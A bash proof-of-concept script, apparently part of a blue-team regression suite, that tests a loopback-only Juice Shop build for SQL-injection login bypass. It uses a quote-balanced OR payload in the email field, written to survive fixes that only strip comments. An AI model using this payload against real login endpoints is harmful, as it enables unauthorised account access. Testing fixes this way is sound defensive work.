#!/usr/bin/env bash
# Blue case owasp-010: single-target PoC variant "jim_or_balanced_quotes".
# Log in as another customer with a quote-balanced OR injection and no SQL
# comment (N16: a fix that strips '--' still lets it through).
#
# Usage: jim_or_balanced_quotes.sh BASE_URL
# Attacks ONE already-running build once and prints exactly one line on stdout:
#   reproduced (exit 0) | not_reproduced (exit 1) | inconclusive (exit 2)
# Diagnostics go to stderr. Benign PoC only; loopback targets only
# (docs/RULES_OF_ENGAGEMENT.md).
set -uo pipefail
verdict() {
  case "$1" in
    reproduced) echo reproduced; exit 0 ;;
    not_reproduced) echo not_reproduced; exit 1 ;;
    *) echo inconclusive; exit 2 ;;
  esac
}
LOOPBACK_RE='^http://(127\.0\.0\.1|localhost|\[::1\]):[0-9]{1,5}/?$'
BASE="${1:-}"
if ! [[ "$BASE" =~ $LOOPBACK_RE ]]; then
  echo "variant: BASE_URL must be a loopback base URL, e.g. http://127.0.0.1:4001" >&2
  verdict inconclusive
fi
BASE="${BASE%/}"
Q="'"
# Any HTTP response (whatever the status) means the service is reachable.
up() { curl -s -o /dev/null --max-time 5 "$BASE/"; }
req() { curl -s --max-time 10 "$@"; }
up || verdict inconclusive
PAYLOAD="{\"email\":\"x${Q} OR email=${Q}jim@juice-sh.op${Q} OR ${Q}a${Q}=${Q}b\",\"password\":\"x\"}"
ATTACK=$(req -X POST "$BASE/rest/user/login" -H 'Content-Type: application/json' -d "$PAYLOAD") || verdict inconclusive
echo "$ATTACK" | grep -q '"umail":"jim@juice-sh.op"' && verdict reproduced
# No side effect: blocked only if the service is still reachable (not crashed).
up || verdict inconclusive
verdict not_reproduced
